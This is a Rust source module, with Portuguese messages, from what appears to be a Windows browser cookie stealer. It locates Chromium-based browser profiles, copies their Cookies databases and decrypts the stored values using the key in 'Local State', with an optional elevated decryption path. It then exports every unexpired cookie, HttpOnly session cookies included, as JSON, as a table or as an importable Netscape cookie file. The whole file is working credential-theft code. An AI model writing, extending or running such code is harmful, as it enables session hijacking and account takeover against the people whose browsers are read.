use std::path::{Path, PathBuf};
use std::time::{SystemTime, UNIX_EPOCH};

use anyhow::{bail, Context, Result};
use rusqlite::{Connection, OpenFlags};
use windows::core::GUID;

use crate::browsers::Profile;
use crate::crypto;

pub struct Cookie {
    pub host: String,
    pub name: String,
    pub value: String,
    pub path: String,
    pub secure: bool,
    pub http_only: bool,
    pub expires: Option<i64>,
}

fn webkit_to_unix(us: i64) -> i64 {
    us / 1_000_000 - 11_644_473_600
}

fn now_unix() -> i64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_secs() as i64)
        .unwrap_or(0)
}

fn db_path(profile: &Path) -> Option<PathBuf> {
    let nested = profile.join("Network").join("Cookies");
    if nested.exists() {
        return Some(nested);
    }
    let flat = profile.join("Cookies");
    flat.exists().then_some(flat)
}

fn copy_db(src: &Path, tmp: &Path) -> Result<PathBuf> {
    let dst = tmp.join("Cookies");
    std::fs::copy(src, &dst).with_context(|| format!("não copiou {}", src.display()))?;

    for ext in ["-wal", "-shm"] {
        let side = src.with_file_name(format!("Cookies{ext}"));
        if side.exists() {
            let _ = std::fs::copy(&side, tmp.join(format!("Cookies{ext}")));
        }
    }
    Ok(dst)
}

fn read(
    db: &Path,
    key: &[u8; 32],
    clsid: Option<&GUID>,
    elevated: bool,
    all: bool,
) -> Result<Vec<Cookie>> {
    let conn = Connection::open_with_flags(db, OpenFlags::SQLITE_OPEN_READ_ONLY)
        .context("não abriu o banco de cookies")?;

    let mut stmt = conn
        .prepare(
            "SELECT host_key, name, encrypted_value, value, path, is_secure, is_httponly, expires_utc
             FROM cookies",
        )
        .context("consulta de cookies falhou (schema inesperado)")?;

    let rows = stmt.query_map([], |r| {
        Ok((
            r.get::<_, String>(0)?,
            r.get::<_, String>(1)?,
            r.get::<_, Vec<u8>>(2).unwrap_or_default(),
            r.get::<_, String>(3).unwrap_or_default(),
            r.get::<_, String>(4).unwrap_or_default(),
            r.get::<_, i64>(5).unwrap_or(0) != 0,
            r.get::<_, i64>(6).unwrap_or(0) != 0,
            r.get::<_, i64>(7).unwrap_or(0),
        ))
    })?;

    let mut out = Vec::new();

    for row in rows.flatten() {
        let (host, name, enc, plain, path, secure, http_only, expires) = row;

        let value = if enc.is_empty() {
            plain
        } else {
            match crypto::decrypt_cookie(&enc, key, &host, clsid, elevated) {
                Ok(v) => v,
                Err(e) => {
                    if all {
                        eprintln!("    cookie {name}@{host}: {e}");
                    }
                    continue;
                }
            }
        };

        if value.is_empty() {
            continue;
        }

        out.push(Cookie {
            host,
            name,
            value,
            path: if path.is_empty() { "/".into() } else { path },
            secure,
            http_only,
            expires: (expires > 0).then(|| webkit_to_unix(expires)),
        });
    }
    Ok(out)
}

pub fn netscape(cookies: &[Cookie]) -> String {
    let mut out = String::from("# Netscape HTTP Cookie File\n");
    for c in cookies {
        let domain = if c.http_only {
            format!("#HttpOnly_{}", c.host)
        } else {
            c.host.clone()
        };
        let subdomains = if c.host.starts_with('.') { "TRUE" } else { "FALSE" };
        let secure = if c.secure { "TRUE" } else { "FALSE" };
        let expires = c.expires.unwrap_or(0);
        out.push_str(&format!(
            "{}\t{}\t{}\t{}\t{}\t{}\t{}\n",
            domain, subdomains, c.path, secure, expires, c.name, c.value
        ));
    }
    out
}

pub fn run(
    user_data: Option<&PathBuf>,
    forced_key: Option<&[u8; 32]>,
    no_elevated: bool,
    all: bool,
    domain: Option<&str>,
    netscape_out: Option<&PathBuf>,
    json: bool,
) -> Result<()> {
    let profiles: Vec<Profile> = match user_data {
        Some(dir) => {
            if !dir.exists() {
                bail!("{} não existe", dir.display());
            }
            crate::browsers::from_user_data(dir.clone())
        }
        None => crate::browsers::discover()?,
    };

    if profiles.is_empty() {
        bail!("nenhum perfil de navegador encontrado");
    }

    let mut collected: Vec<Cookie> = Vec::new();

    for p in &profiles {
        let Some(src) = db_path(&p.dir) else {
            continue;
        };
        eprintln!("[*] {}", p.browser);

        let key = match forced_key {
            Some(k) => *k,
            None => match crypto::key_from_local_state(&p.user_data.join("Local State")) {
                Ok(k) => k,
                Err(e) => {
                    eprintln!("    chave: {e}");
                    continue;
                }
            },
        };

        let tmp = tempfile::tempdir()?;
        let copied = copy_db(&src, tmp.path())?;

        match read(&copied, &key, p.clsid.as_ref(), !no_elevated, all) {
            Ok(mut list) => collected.append(&mut list),
            Err(e) => eprintln!("    {e}"),
        }
    }

    if let Some(needle) = domain {
        let needle = needle.to_ascii_lowercase();
        collected.retain(|c| c.host.to_ascii_lowercase().contains(&needle));
    }

    let now = now_unix();
    collected.retain(|c| c.expires.is_none_or(|e| e > now));

    if collected.is_empty() {
        eprintln!("[-] nenhum cookie legível (tente --all)");
        return Ok(());
    }

    if let Some(path) = netscape_out {
        std::fs::write(path, netscape(&collected))?;
        eprintln!("[+] {} cookie(s) em {}", collected.len(), path.display());
        return Ok(());
    }

    if json {
        let arr: Vec<_> = collected
            .iter()
            .map(|c| {
                serde_json::json!({
                    "host": c.host,
                    "name": c.name,
                    "value": c.value,
                    "path": c.path,
                    "secure": c.secure,
                    "http_only": c.http_only,
                    "expires": c.expires,
                })
            })
            .collect();
        println!("{}", serde_json::to_string_pretty(&arr)?);
        return Ok(());
    }

    let w = collected
        .iter()
        .map(|c| c.host.len())
        .max()
        .unwrap_or(4)
        .clamp(4, 30);

    println!("{:<w$} {:<18} {}", "HOST", "NOME", "VALOR", w = w);
    for c in &collected {
        let val: String = c.value.chars().take(40).collect();
        println!("{:<w$} {:<18} {}", c.host, c.name, val, w = w);
    }
    eprintln!("[+] {} cookie(s)", collected.len());
    Ok(())
}